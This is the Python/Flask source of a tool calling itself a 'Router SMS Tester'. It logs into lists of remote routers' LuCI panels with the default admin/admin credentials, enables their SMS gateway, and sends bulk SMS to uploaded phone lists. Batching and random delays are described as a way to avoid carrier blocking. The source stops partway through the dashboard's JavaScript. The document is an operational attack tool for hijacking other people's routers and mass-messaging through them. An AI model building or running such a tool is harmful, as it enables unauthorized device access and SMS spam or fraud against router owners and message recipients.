#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
As3ad Platform - Router SMS Tester
Sends SMS through each router in batches, logging each batch in real-time.
"""

import os
import json
import time
import random
import threading
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from flask import Flask, request, render_template_string, session, redirect, url_for, Response, jsonify

try:
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    pass

app = Flask(__name__)
app.secret_key = "As3ad_Enterprise_Secret_2024"

# ====================== System Files ======================
TARGETS_FILE    = "targets.txt"
PHONES_FILE     = "phones.txt"
TEXTS_FILE      = "texts.txt"
CHECKED_FILE    = "sms_checked.txt"
SUCCESS_FILE    = "sms_success.txt"
OPERATIONS_FILE = "operations.jsonl"
JOB_STATUS_FILE = "job_status.json"

# ====================== Default Credentials ======================
DEFAULT_SMS_USER    = "smsuser"
DEFAULT_SMS_PASS    = "123456"
DEFAULT_ROUTER_USER = "admin"
DEFAULT_ROUTER_PASS = "admin"

# ====================== Job state ======================
job_lock = threading.Lock()
current_job = {
    "running": False,
    "stop_requested": False,
    "total": 0,
    "done": 0,
    "success": 0,
    "failed": 0,
    "current_target": "",
    "started_at": None,
    "messages_per_ip": 1,
    "workers": 4,
    "delay_min": 8,
    "delay_max": 18,
    "phones_per_batch": 5,
    "batch_delay_min": 10,
    "batch_delay_max": 20,
    "phones": [],
    "mode": "number",
}

# ====================== Helpers ======================

def load_json(path, default=None):
    if default is None:
        default = {}
    if os.path.exists(path):
        try:
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            pass
    return default

def save_json(path, data):
    with open(path, "w", encoding="utf-8") as f:
        json.dump(data, f, ensure_ascii=False, indent=2)

def load_lines(path):
    if not os.path.exists(path):
        return []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [line.strip() for line in f if line.strip() and not line.startswith("#")]

def append_line(path, line):
    with open(path, "a", encoding="utf-8") as f:
        f.write(line + "\n")
        f.flush()
        try:
            os.fsync(f.fileno())
        except Exception:
            pass

def normalize_target(target):
    target = target.strip()
    if not target:
        return None
    if ":" in target:
        host, port = target.rsplit(":", 1)
        return f"{host.strip()}:{port.strip()}"
    return f"{target.strip()}:443"

def normalize_phone(phone):
    phone = (phone or "").strip()
    if not phone:
        return None
    for ch in (" ", "-", "(", ")", "\t"):
        phone = phone.replace(ch, "")
    return phone or None

def load_checked():
    s = set()
    for line in load_lines(CHECKED_FILE):
        key = line.split("|")[0].strip()
        n = normalize_target(key)
        if n:
            s.add(n)
    return s

def load_success_count():
    return len(load_lines(SUCCESS_FILE))

def append_operation(op):
    with open(OPERATIONS_FILE, "a", encoding="utf-8") as f:
        f.write(json.dumps(op, ensure_ascii=False) + "\n")
        f.flush()
        try:
            os.fsync(f.fileno())
        except Exception:
            pass

def load_operations():
    ops = []
    if os.path.exists(OPERATIONS_FILE):
        with open(OPERATIONS_FILE, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if not line:
                    continue
                try:
                    ops.append(json.loads(line))
                except Exception:
                    pass
    return ops

# ====================== Router Logic ======================

def router_login(session, host, port):
    for protocol in ("https", "http"):
        try:
            base = f"{protocol}://{host}:{port}"
            url = f"{base}/cgi-bin/luci"
            data = {
                "luci_username": DEFAULT_ROUTER_USER,
                "luci_password": DEFAULT_ROUTER_PASS
            }
            headers = {
                "Content-Type": "application/x-www-form-urlencoded",
                "Origin": base,
                "Referer": url,
                "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36"
            }
            r = session.post(url, data=data, headers=headers, timeout=12, allow_redirects=False)
            if r.status_code in (301, 302):
                loc = r.headers.get("Location", "")
                if "stok=" in loc:
                    stok = loc.split("stok=")[1].split("/")[0].split(";")[0]
                    return protocol, stok
            if r.status_code == 200 and "stok=" in r.url:
                stok = r.url.split("stok=")[1].split("/")[0]
                return protocol, stok
        except Exception:
            continue
    return None, None

def enable_sms_gateway(session, protocol, host, port, stok):
    base = f"{protocol}://{host}:{port}"
    url = f"{base}/cgi-bin/luci/;stok={stok}/admin/services/sms/smsgateway"
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
        "Origin": base,
        "Referer": url + "/",
    }
    try:
        session.get(url + "/", headers=headers, timeout=10)
    except Exception:
        pass

    try:
        files = {
            "cbi.submit": (None, "1"),
            "cbi.cbe.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.username": (None, DEFAULT_SMS_USER),
            "cbid.sms.gateway.password": (None, DEFAULT_SMS_PASS),
            "cbi.apply": (None, "Save & Apply")
        }
        r = session.post(url, files=files, headers=headers, timeout=15)
        if r.status_code == 200:
            return True
    except Exception:
        pass

    try:
        data = {
            "cbi.submit": "1",
            "cbi.cbe.sms.gateway.enabled": "1",
            "cbid.sms.gateway.enabled": "1",
            "cbid.sms.gateway.username": DEFAULT_SMS_USER,
            "cbid.sms.gateway.password": DEFAULT_SMS_PASS,
            "cbi.apply": "Save & Apply"
        }
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        r = session.post(url, data=data, headers=headers, timeout=15)
        if r.status_code == 200:
            return True
    except Exception:
        pass
    return False

def send_sms(session, protocol, host, port, phone, text):
    url = f"{protocol}://{host}:{port}/cgi-bin/sms_send"
    params = {
        "username": DEFAULT_SMS_USER,
        "password": DEFAULT_SMS_PASS,
        "number": phone,
        "text": text
    }
    try:
        r = session.get(url, params=params, timeout=12)
        return r.status_code == 200, (r.text or "")[:120]
    except Exception as e:
        return False, str(e)[:120]

def process_one_target(target, seq_num, phones, messages_per_ip,
                       delay_min, delay_max, texts_list,
                       phones_per_batch, batch_delay_min, batch_delay_max,
                       stop_event):
    """
    Process one router. Sends batches and logs each batch immediately.
    """
    full = normalize_target(target)
    if not full:
        return full, False, "INVALID TARGET"

    host, port = full.split(":")
    session = requests.Session()
    session.verify = False

    protocol, stok = router_login(session, host, port)
    if not stok:
        return full, False, "LOGIN FAIL"

    if not enable_sms_gateway(session, protocol, host, port, stok):
        time.sleep(1)
        if not enable_sms_gateway(session, protocol, host, port, stok):
            return full, False, "GATEWAY FAIL"

    time.sleep(1.5)

    # Determine texts for each round
    mode = "text" if texts_list else "number"
    round_texts = []
    for i in range(messages_per_ip):
        if texts_list:
            base_text = random.choice(texts_list)
            if messages_per_ip > 1:
                round_texts.append(f"{base_text} ({i+1})")
            else:
                round_texts.append(base_text)
        else:
            if messages_per_ip == 1:
                round_texts.append(str(seq_num))
            else:
                round_texts.append(f"{seq_num}-{i+1}")

    # Split phones into batches
    phones_per_batch = max(1, phones_per_batch)
    batches = [phones[i:i+phones_per_batch] for i in range(0, len(phones), phones_per_batch)]
    
    total_success = 0
    total_sends = 0

    for i, text in enumerate(round_texts):
        if stop_event.is_set():
            break
        for batch_idx, batch in enumerate(batches):
            if stop_event.is_set():
                break
                
            # Process a single batch
            batch_results = []
            for phone in batch:
                if stop_event.is_set():
                    break
                ok, _ = send_sms(session, protocol, host, port, phone, text)
                batch_results.append({
                    "phone": phone,
                    "text": text,
                    "ok": bool(ok),
                    "round": i + 1,
                    "batch": batch_idx + 1,
                })
                time.sleep(0.5)
                
            # --- REAL-TIME LOGGING ---
            # Log this specific batch immediately so the user sees it in /logs
            op = {
                "ts": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                "target": full,
                "seq": seq_num,
                "mode": mode,
                "round": i + 1,
                "batch": batch_idx + 1,
                "total_batches": len(batches),
                "results": batch_results,
            }
            append_operation(op)

            # Update current job status so the dashboard shows "Batch X/Y"
            with job_lock:
                current_job["current_target"] = f"{full} (Batch {batch_idx+1}/{len(batches)})"
                save_json(JOB_STATUS_FILE, current_job)
            # -------------------------

            # Calculate totals
            total_success += sum(1 for r in batch_results if r["ok"])
            total_sends += len(batch_results)

            # Delay between batches
            if batch_idx < len(batches) - 1 and not stop_event.is_set():
                time.sleep(random.uniform(batch_delay_min, batch_delay_max))
                
        # Delay between rounds
        if i < len(round_texts) - 1 and not stop_event.is_set():
            time.sleep(random.uniform(delay_min, delay_max))

    if total_success > 0:
        return full, True, f"SENT {total_success}/{total_sends} (id={seq_num})"
    return full, False, "SMS FAIL"

# ====================== Job Runner ======================

def run_job(phones, messages_per_ip, workers, delay_min, delay_max,
            phones_per_batch, batch_delay_min, batch_delay_max,
            selected_targets=None):
    global current_job

    texts_list = load_lines(TEXTS_FILE)

    stop_event = threading.Event()
    with job_lock:
        current_job.update({
            "stop_requested": False,
            "running": True,
            "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "phones": phones,
            "messages_per_ip": messages_per_ip,
            "workers": workers,
            "delay_min": delay_min,
            "delay_max": delay_max,
            "phones_per_batch": phones_per_batch,
            "batch_delay_min": batch_delay_min,
            "batch_delay_max": batch_delay_max,
            "done": 0,
            "success": 0,
            "failed": 0,
            "mode": "text" if texts_list else "number",
        })

    all_targets = load_lines(TARGETS_FILE)

    seq_map = {}
    for i, t in enumerate(all_targets):
        key = normalize_target(t)
        if key:
            seq_map[key] = i + 1

    already = load_checked()

    selected_set = None
    if selected_targets is not None:
        selected_set = set(normalize_target(t) for t in selected_targets if t)

    remaining = []
    for t in all_targets:
        key = normalize_target(t)
        if not key:
            continue
        if key in already:
            continue
        if selected_set is not None and key not in selected_set:
            continue
        remaining.append(t)

    with job_lock:
        current_job["total"] = len(remaining)
        save_json(JOB_STATUS_FILE, current_job)

    if not remaining:
        with job_lock:
            current_job["running"] = False
            save_json(JOB_STATUS_FILE, current_job)
        return

    def worker_wrapper(target):
        if current_job.get("stop_requested"):
            stop_event.set()
            return None
        
        with job_lock:
            current_job["current_target"] = target
            save_json(JOB_STATUS_FILE, current_job)
            
        key = normalize_target(target)
        seq_num = seq_map.get(key, 0)
        
        return process_one_target(
            target, seq_num, phones, messages_per_ip,
            delay_min, delay_max, texts_list,
            phones_per_batch, batch_delay_min, batch_delay_max,
            stop_event
        )

    try:
        with ThreadPoolExecutor(max_workers=workers) as executor:
            futures = {executor.submit(worker_wrapper, t): t for t in remaining}
            for future in as_completed(futures):
                if current_job.get("stop_requested"):
                    stop_event.set()
                    break
                result = future.result()
                if result is None:
                    continue
                target, ok, msg = result
                append_line(CHECKED_FILE, target)
                
                with job_lock:
                    current_job["done"] += 1
                    if ok:
                        current_job["success"] += 1
                        append_line(SUCCESS_FILE, f"{target} | {msg}")
                    else:
                        current_job["failed"] += 1
                    save_json(JOB_STATUS_FILE, current_job)
    except Exception as e:
        with job_lock:
            current_job["current_target"] = f"ERROR: {e}"
    finally:
        with job_lock:
            current_job["running"] = False
            current_job["current_target"] = ""
            save_json(JOB_STATUS_FILE, current_job)

# ====================== UI ======================

LOGIN_HTML = """
<!DOCTYPE html>
<html lang="en" dir="ltr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>As3ad | Login</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700;900&display=swap" rel="stylesheet">
<style>
:root{--bg:#050810;--panel:rgba(15,23,42,.85);--primary:#00f0ff;--text:#e2e8f0;--muted:#64748b;--danger:#f43f5e;--border:rgba(0,240,255,.2)}
*{box-sizing:border-box;margin:0;padding:0;font-family:'Cairo',sans-serif}
body{background:var(--bg);color:var(--text);display:flex;justify-content:center;align-items:center;height:100vh;background-image:radial-gradient(circle at 10% 20%,rgba(0,240,255,.12) 0%,transparent 40%),radial-gradient(circle at 90% 80%,rgba(16,185,129,.08) 0%,transparent 40%)}
.box{background:var(--panel);backdrop-filter:blur(20px);padding:45px 35px;border-radius:22px;box-shadow:0 25px 50px rgba(0,0,0,.5),inset 0 0 0 1px var(--border);width:100%;max-width:400px;text-align:center}
.logo{font-size:42px;margin-bottom:12px;filter:drop-shadow(0 0 10px var(--primary))}
h2{font-weight:900;font-size:26px;margin-bottom:6px}
.sub{color:var(--muted);margin-bottom:28px;font-size:14px;font-weight:600}
.ig{margin-bottom:16px;text-align:left}
label{display:block;margin-bottom:6px;font-size:13px;color:#94a3b8;font-weight:700}
input{width:100%;padding:14px;background:rgba(0,0,0,.3);border:1px solid #334155;border-radius:11px;color:#fff;outline:none;font-size:15px}
input:focus{border-color:var(--primary);box-shadow:0 0 12px rgba(0,240,255,.2)}
button{width:100%;padding:15px;background:var(--primary);color:#000;border:none;border-radius:11px;font-size:16px;font-weight:900;cursor:pointer;margin-top:8px}
button:hover{opacity:.9;transform:translateY(-1px)}
.err{color:var(--danger);background:rgba(244,63,94,.1);padding:10px;border-radius:8px;margin-bottom:16px;font-size:13px;border:1px solid rgba(244,63,94,.3)}
</style>
</head>
<body>
<div class="box">
<div class="logo">⚡</div>
<h2>As3ad Platform</h2>
<p class="sub">Router SMS Tester</p>
{% if error %}<div class="err">{{ error }}</div>{% endif %}
<form method="POST">
<div class="ig"><label>Username</label><input type="text" name="username" required autocomplete="off"></div>
<div class="ig"><label>Password</label><input type="password" name="password" required></div>
<button type="submit">Login</button>
</form>
</div>
</body>
</html>
"""

DASHBOARD_HTML = """
<!DOCTYPE html>
<html lang="en" dir="ltr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>As3ad | Router Tester</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700;900&display=swap" rel="stylesheet">
<style>
:root{--bg:#050810;--panel:#0f172a;--primary:#00f0ff;--success:#10b981;--danger:#f43f5e;--warning:#f59e0b;--text:#e2e8f0;--muted:#64748b;--border:#1e293b}
*{box-sizing:border-box;margin:0;padding:0;font-family:'Cairo',sans-serif}
body{background:var(--bg);color:var(--text);min-height:100vh}
.top{background:var(--panel);border-bottom:1px solid var(--border);padding:16px 24px;display:flex;justify-content:space-between;align-items:center}
.brand{font-size:22px;font-weight:900;display:flex;align-items:center;gap:8px}
.brand span{color:var(--primary);filter:drop-shadow(0 0 6px var(--primary))}
.nav-links{display:flex;gap:18px;align-items:center}
.nav-links a{text-decoration:none;font-weight:700;font-size:14px}
.nav-links .logs-link{color:var(--primary)}
.nav-links .logout{color:var(--danger)}
.wrap{max-width:960px;margin:0 auto;padding:28px 18px}
h1{font-size:24px;font-weight:900;margin-bottom:22px}
.card{background:var(--panel);border:1px solid var(--border);border-radius:16px;padding:24px;margin-bottom:20px}
.card-title{font-size:17px;font-weight:800;margin-bottom:18px;padding-bottom:12px;border-bottom:1px solid var(--border)}
.fg{margin-bottom:16px}
label{display:block;margin-bottom:7px;font-size:13px;color:var(--muted);font-weight:700}
input,select,textarea{width:100%;padding:12px;background:rgba(0,0,0,.3);border:1px solid #334155;border-radius:10px;color:#fff;outline:none;font-size:14px}
input:focus,select:focus,textarea:focus{border-color:var(--primary)}
textarea{min-height:90px;resize:vertical;direction:ltr;text-align:left;font-family:monospace}
.row{display:grid;grid-template-columns:1fr 1fr;gap:14px}
.btn{padding:13px 18px;border:none;border-radius:10px;font-weight:800;cursor:pointer;font-size:14px;display:inline-flex;align-items:center;gap:8px;transition:.2s}
.btn-p{background:var(--primary);color:#000}
.btn-s{background:var(--success);color:#fff}
.btn-d{background:var(--danger);color:#fff}
.btn-w{background:var(--warning);color:#000}
.btn-sm{padding:8px 12px;font-size:12px}
.btn:disabled{opacity:.45;cursor:not-allowed}
.btns{display:flex;flex-wrap:wrap;gap:10px;margin-top:12px}
.stat{display:grid;grid-template-columns:repeat(4,1fr);gap:12px;margin-bottom:18px}
.stat-box{background:rgba(0,0,0,.35);border:1px solid var(--border);border-radius:12px;padding:14px;text-align:center}
.stat-box .n{font-size:22px;font-weight:900;color:var(--primary)}
.stat-box .l{font-size:12px;color:var(--muted);margin-top:4px}
.info{background:rgba(0,240,255,.05);border:1px solid rgba(0,240,255,.18);border-radius:10px;padding:14px;font-size:13px;line-height:1.7;margin-bottom:16px}
.info a{color:var(--primary)}
.ok{color:var(--success)}.fail{color:var(--danger)}
.progress-bar{height:8px;background:#1e293b;border-radius:4px;overflow:hidden;margin:12px 0}
.progress-bar div{height:100%;background:var(--primary);transition:width .3s}
.targets-list{max-height:380px;overflow-y:auto;background:rgba(0,0,0,.25);border:1px solid var(--border);border-radius:10px;padding:10px;margin-top:10px}
.target-item{display:flex;align-items:center;gap:10px;padding:8px 10px;border-radius:8px;font-family:monospace;font-size:13px;color:#cbd5e1;cursor:pointer}
.target-item:hover{background:rgba(0,240,255,.05)}
.target-item input[type=checkbox]{width:auto;margin:0;cursor:pointer;transform:scale(1.15)}
.target-item .seq{color:var(--primary);font-weight:900;min-width:44px}
.targets-toolbar{display:flex;gap:8px;align-items:center;flex-wrap:wrap;margin-top:10px;font-size:13px;color:var(--muted)}
.targets-toolbar .count{color:var(--primary);font-weight:700}
.phones-count{font-size:12px;color:var(--muted);margin-top:6px}
.phones-count b{color:var(--primary)}
.mode-badge{display:inline-block;padding:3px 10px;border-radius:20px;font-size:11px;font-weight:900;margin-left:8px}
.mode-number{background:rgba(0,240,255,.15);color:var(--primary);border:1px solid rgba(0,240,255,.35)}
.mode-text{background:rgba(16,185,129,.15);color:var(--success);border:1px solid rgba(16,185,129,.35)}
.batch-hint{background:rgba(245,158,11,.08);border:1px solid rgba(245,158,11,.3);border-radius:10px;padding:12px;font-size:13px;line-height:1.7;margin-top:8px}
.batch-hint b{color:var(--warning)}
@media(max-width:700px){.row,.stat{grid-template-columns:1fr 1fr}.stat{grid-template-columns:1fr 1fr}}
</style>
</head>
<body>
<div class="top">
  <div class="brand"><span>⚡</span> As3ad Router Tester</div>
  <div class="nav-links">
    <a href="/logs" class="logs-link">📋 Operations Log</a>
    <a href="/logout" class="logout">Logout</a>
  </div>
</div>

<div class="wrap">
  <h1>Router SMS Tester</h1>

  <div class="info">
    Each router sends a numbered SMS (or a custom text) to <b>every</b> phone in your list,
    <b>split into small batches</b> to avoid carrier blocking.
    Open the <a href="/logs">Operations Log</a> to see exactly what was sent.
  </div>

  <div class="stat">
    <div class="stat-box"><div class="n" id="sTotal">0</div><div class="l">Remaining</div></div>
    <div class="stat-box"><div class="n" id="sDone">0</div><div class="l">Processed</div></div>
    <div class="stat-box"><div class="n ok" id="sSuccess">0</div><div class="l">Success</div></div>
    <div class="stat-box"><div class="n fail" id="sFailed">0</div><div class="l">Failed</div></div>
  </div>
  <div class="progress-bar"><div id="prog" style="width:0%"></div></div>
  <div class="info" id="statusLine">Status: Idle</div>

  <!-- 1. Targets -->
  <div class="card">
    <div class="card-title">1) Target Addresses (IP:Port)</div>
    <div class="fg">
      <label>Upload .txt file (one ip:port per line)</label>
      <input type="file" id="targetsFile" accept=".txt">
    </div>
    <div class="fg">
      <label>Or paste addresses here</label>
      <textarea id="targetsPaste" placeholder="192.168.1.1:443&#10;10.0.0.5:8443"></textarea>
    </div>
    <button class="btn btn-p" onclick="saveTargets()">💾 Save Targets</button>
    <span id="targetsInfo" style="margin-left:12px;font-size:13px;color:var(--muted)"></span>

    <div class="targets-toolbar" id="targetsToolbar" style="display:none">
      <button class="btn btn-p btn-sm" onclick="selectAll(true)">✓ Select All</button>
      <button class="btn btn-w btn-sm" onclick="selectAll(false)">✗ Deselect All</button>
      <button class="btn btn-p btn-sm" onclick="selectOnlyUnchecked()">Only Untested</button>
      <button class="btn btn-s btn-sm" onclick="exportSelected()">⬇ Export Selected</button>
      <span>Selected: <span class="count" id="selectedCount">0</span> / <span id="totalCount">0</span></span>
    </div>
    <div class="targets-list" id="targetsList" style="display:none"></div>
  </div>

  <!-- 2. Phones -->
  <div class="card">
    <div class="card-title">2) Recipient Phone Numbers</div>
    <div class="fg">
      <label>Upload .txt file (one number per line)</label>
      <input type="file" id="phonesFile" accept=".txt" onchange="loadPhonesFromFile(this)">
    </div>
    <div class="fg">
      <label>Or paste numbers here (one per line)</label>
      <textarea id="phonesInput" placeholder="+972500000001&#10;+972500000002&#10;+972500000003"></textarea>
    </div>
    <button class="btn btn-p" onclick="savePhones()">💾 Save Phones</button>
    <span id="phonesInfo" style="margin-left:12px;font-size:13px;color:var(--muted)"></span>
    <div class="phones-count">Currently: <b id="phonesCount">0</b> phone number(s)</div>
  </div>

  <!-- 3. Texts -->
  <div class="card">
    <div class="card-title">3) Message Text File (Optional)</div>
    <div class="fg">
      <label>Upload .txt file (one text per line) — if provided, texts are used instead of router numbers</label>
      <input type="file" id="textsFile" accept=".txt" onchange="loadTextsFromFile(this)">
    </div>
    <div class="fg" id="textsPreviewBox" style="display:none">
      <label>Preview — <span id="textsCount">0</span> text(s) loaded</label>
      <textarea id="textsInput" style="min-height:140px"></textarea>
    </div>
    <div style="display:flex;gap:10px;flex-wrap:wrap;margin-top:6px">
      <button class="btn btn-p" onclick="saveTexts()">💾 Save Texts</button>
      <button class="btn btn-w" onclick="clearTexts()">🗑 Clear Texts</button>
      <span id="textsInfo" style="font-size:13px;color:var(--muted);align-self:center"></span>
    </div>
    <div class="info" style="margin-top:14px;margin-bottom:0">
      <b>Mode:</b> <span id="currentMode" class="mode-badge mode-number">Number</span><br>
      <b>If a text file is loaded</b> → each router sends a <u>random text</u> from it.<br>
      <b>If no text file</b> → each router sends its <b>sequence number</b>.
    </div>
  </div>

  <!-- 4. Settings -->
  <div class="card">
    <div class="card-title">4) Sending Settings</div>
    <div class="row">
      <div class="fg">
        <label>Messages per router</label>
        <input type="number" id="msgPerIp" value="1" min="1" max="20">
      </div>
      <div class="fg">
        <label>Concurrent workers (3-8)</label>
        <input type="number" id="workers" value="4" min="1" max="8">
      </div>
    </div>
    <div class="row">
      <div class="fg">
        <label>Phones per batch</label>
        <input type="number" id="phonesPerBatch" value="5" min="1" max="50">
      </div>
      <div class="fg">
        <label>Delay between batches (seconds)</label>
        <div style="display:flex;gap:8px">
          <input type="number" id="batchDelayMin" value="10" min="1" max="300" placeholder="min sec">
          <input type="number" id="batchDelayMax" value="20" min="1" max="300" placeholder="max sec">
        </div>
      </div>
    </div>
    <div class="fg">
      <label>Delay between rounds (if messages per router &gt; 1) (seconds)</label>
      <div style="display:flex;gap:8px">
        <input type="number" id="delayMin" value="8" min="3" max="60" placeholder="min sec">
        <input type="number" id="delayMax" value="18" min="5" max="90" placeholder="max sec">
      </div>
    </div>
    <div class="batch-hint">
      <b>ℹ How batching works:</b>
      With <b>50 phones</b> and <b>5 per batch</b> → each router sends 5 SMS, waits, sends 5 more, waits…
      until all 50 are done. This protects the router from being blocked by the carrier.
    </div>
  </div>

  <!-- 5. Controls -->
  <div class="card">
    <div class="card-title">5) Controls</div>
    <div class="btns">
      <button class="btn btn-s" id="btnStart" onclick="startJob()">▶ Start / Resume</button>
      <button class="btn btn-d" id="btnStop" onclick="stopJob()" disabled>⏹ Stop</button>
      <button class="btn btn-w" onclick="resetProgress()">↺ Reset Progress</button>
      <button class="btn btn-p" onclick="downloadTermux()">⬇ Download Termux Script</button>
      <button class="btn btn-p" onclick="downloadSuccess()">⬇ Download Success Results</button>
      <button class="btn btn-p" onclick="window.location.href='/logs'">📋 Open Operations Log</button>
    </div>
  </div>
</div>

<script>
let allTargets = [];
let checkedTargets = new Set();

/* ---------- Targets ---------- */

async function saveTargets(){
  const file = document.getElementById('targetsFile').files[0];
  const paste = document.getElementById('targetsPaste').value;
  const fd = new FormData();
  if(file) fd.append('file', file);
  fd.append('paste', paste);
  const r = await fetch('/api/save-targets', {method:'POST', body:fd});
  const d = await r.json();
  document.getElementById('targetsInfo').innerText = d.message || '';
  await loadTargetsList();
  refreshStatus();
}

async function loadTargetsList(){
  const r = await fetch('/api/targets');
  const d = await r.json();
  allTargets = d.targets || [];
  checkedTargets = new Set(d.checked || []);
  renderTargetsList();
}

function renderTargetsList(){
  const listEl = document.getElementById('targetsList');
  const toolbar = document.getElementById('targetsToolbar');
  if(!allTargets.length){
    listEl.style.display = 'none';
    toolbar.style.display = 'none';
    return;
  }
  listEl.style.display = 'block';
  toolbar.style.display = 'flex';
  listEl.innerHTML = allTargets.map((t, i) => {
    const isChecked = !checkedTargets.has(t);
    return `<label class="target-item">
      <input type="checkbox" class="target-cb" data-target="${t}" ${isChecked ? 'checked' : ''} onchange="updateSelectedCount()">
      <span class="seq">${i+1}.</span>
      <span>${t}</span>
    </label>`;
  }).join('');
  document.getElementById('totalCount').innerText = allTargets.length;
  updateSelectedCount();
}

function updateSelectedCount(){
  const n = document.querySelectorAll('.target-cb:checked').length;
  document.getElementById('selectedCount').innerText = n;
}

function selectAll(val){
  document.querySelectorAll('.target-cb').forEach(cb => cb.checked = val);
  updateSelectedCount();
}

function selectOnlyUnchecked(){
  document.querySelectorAll('.target-cb').forEach(cb => {
    const t = cb.getAttribute('data-target');
    cb.checked = !checkedTargets.has(t);
  });
  updateSelectedCount();
}

function exportSelected(){
  const selected = Array.from(document.querySelectorAll('.target-cb:checked'))
    .map(cb => cb.getAttribute('data-target'));
  if(!selected.length){ alert('No targets selected'); return; }
  const content = selected.join('\\n') + '\\n';
  const blob = new Blob([content], {type: 'text/plain;charset=utf-8'});
  const url = URL.createObjectURL(blob);
  const stamp = new Date().toISOString().slice(0,10);
  const a = document.createElement('a');
  a.href = url;
  a.download = 'selected_targets_' + stamp + '.txt';
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  URL.revokeObjectURL(url);
}

/* ---------- Phones ---------- */

function loadPhonesFromFile(input){
  const f = input.files[0];
  if(!f) return;
  const reader = new FileReader();
  reader.onload = (e) => {
    document.getElementById('phonesInput').value = e.target.result;
    updatePhonesCount();
  };
  reader.readAsText(f);
}

function updatePhonesCount(){
  const lines = document.getElementById('phonesInput').value
    .split('\\n').map(s => s.trim()).filter(Boolean);
  document.getElementById('phonesCount').innerText = lines.length;
}

async function loadPhones(){
  const r = await fetch('/api/phones');
  const d = await r.json();
  document.getElementById('phonesInput').value = (d.phones || []).join('\\n');
  updatePhonesCount();
}

async function savePhones(){
  const phones = getPhonesList();
  const r = await fetch('/api/save-phones', {
    method:'POST',
    headers:{'Content-Type':'application/json'},
    body: JSON.stringify({phones})
  });
  const d = await r.json();
  document.getElementById('phonesInfo').innerText = d.message || '';
  updatePhonesCount();
}

document.getElementById('phonesInput').addEventListener('input', updatePhonesCount);

function getPhonesList(){
  return document.getElementById('phonesInput').value
    .split('\\n').map(s => s.trim()).filter(Boolean);
}

/* ---------- Texts ---------- */

function loadTextsFromFile(input){
  const f = input.files[0];
  if(!f) return;
  const reader = new FileReader();
  reader.onload = (e) => {
    document.getElementById('textsInput').value = e.target.result;
    document.getElementById('textsPreviewBox').style.display = 'block';
    updateTextsCount();
  };
  reader.readAsText(f);
}

function updateTextsCount(){
  const n = document.getElementById('textsInput').value
    .split('\\n').map(s => s.trim()).filter(Boolean).length;
  document.getElementById('textsCount').innerText = n;
  updateModeBadge(n);
}

function updateModeBadge(n){
  const el = document.getElementById('currentMode');
  if(n > 0){
    el.textContent = 'Text';
    el.className = 'mode-badge mode-text';
  } else {
    el.textContent = 'Number';
    el.className = 'mode-badge mode-number';
  }
}

document.getElementById('textsInput')?.addEventListener('input', updateTextsCount);

async function loadTexts(){
  const r = await fetch('/api/texts');
  const d = await r.json();
  const texts = d.texts || [];
  if(texts.length){
    document.getElementById('textsInput').value = texts.join('\\n');
    document.getElementById('textsPreviewBox').style.display = 'block';
  }
  document.getElementById('textsCount').innerText = texts.length;
  updateModeBadge(texts.length);
}

async function saveTexts(){
  const texts = document.getElementById('textsInput').value
    .split('\\n').map(s => s.trim()).filter(Boolean);
  const r = await fetch('/api/save-texts', {
    method:'POST',
    headers:{'Content-Type':'application/json'},
    body: JSON.stringify({texts})
  });
  const d = await r.json();
  document.getElementById('textsInfo').innerText = d.message || '';
  updateModeBadge(texts.length);
}

async function clearTexts(){
  if(!confirm('Clear all saved texts? Numbers will be used again.')) return;
  await fetch('/api/clear-texts', {method:'POST'});
  document.getElementById('textsInput').value = '';
  document.getElementById('textsPreviewBox').style.display = 'none';
  document.getElementById('textsInfo').innerText = 'Texts cleared — number mode active';
  updateModeBadge(0);
}

/* ---------- Job control ---------- */

async function startJob(){
  const phones = getPhonesList();
  if(!phones.length){ alert('Please add at least one phone number'); return; }

  const selected = Array.from(document.querySelectorAll('.target-cb:checked'))
    .map(cb => cb.getAttribute('data-target'));
  if(!selected.length){ alert('Please select at least one target'); return; }

  const body = {
    phones,
    messages_per_ip: parseInt(document.getElementById('msgPerIp').value)||1,
    workers: parseInt(document.getElementById('workers').value)||4,
    delay_min: parseInt(document.getElementById('delayMin').value)||8,
    delay_max: parseInt(document.getElementById('delayMax').value)||18,
    phones_per_batch: parseInt(document.getElementById('phonesPerBatch').value)||5,
    batch_delay_min: parseInt(document.getElementById('batchDelayMin').value)||10,
    batch_delay_max: parseInt(document.getElementById('batchDelayMax').value)||20,
    selected_targets: selected
  };
  const r = await fetch('/api/start', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify(body)});
  const d = await r.json();
  if(!r.ok){ alert(d.error||'Error'); return; }
  document.getElementById('btnStart').disabled = true;
  document.getElementById('btnStop').disabled = false;
  pollStatus();
}

async function stopJob(){
  await fetch('/api/stop', {method:'POST'});
  document.getElementById('btnStart').disabled = false;
  document.getElementById('btnStop').disabled = true;
}

async function resetProgress(){
  if(!confirm('Reset all progress? This will clear checked/success files (logs are kept).')) return;
  await fetch('/api/reset', {method:'POST'});
  await loadTargetsList();
  refreshStatus();
}

function downloadTermux(){ window.location.href = '/api/termux-script'; }
function downloadSuccess(){ window.location.href = '/api/download-success'; }

async function refreshStatus(){
  const r = await fetch('/api/status');
  const d = await r.json();
  document.getElementById('sTotal').innerText = d.total || 0;
  document.getElementById('sDone').innerText = d.done || 0;
  document.getElementById('sSuccess').innerText = d.success || 0;
  document.getElementById('sFailed').innerText = d.failed || 0;
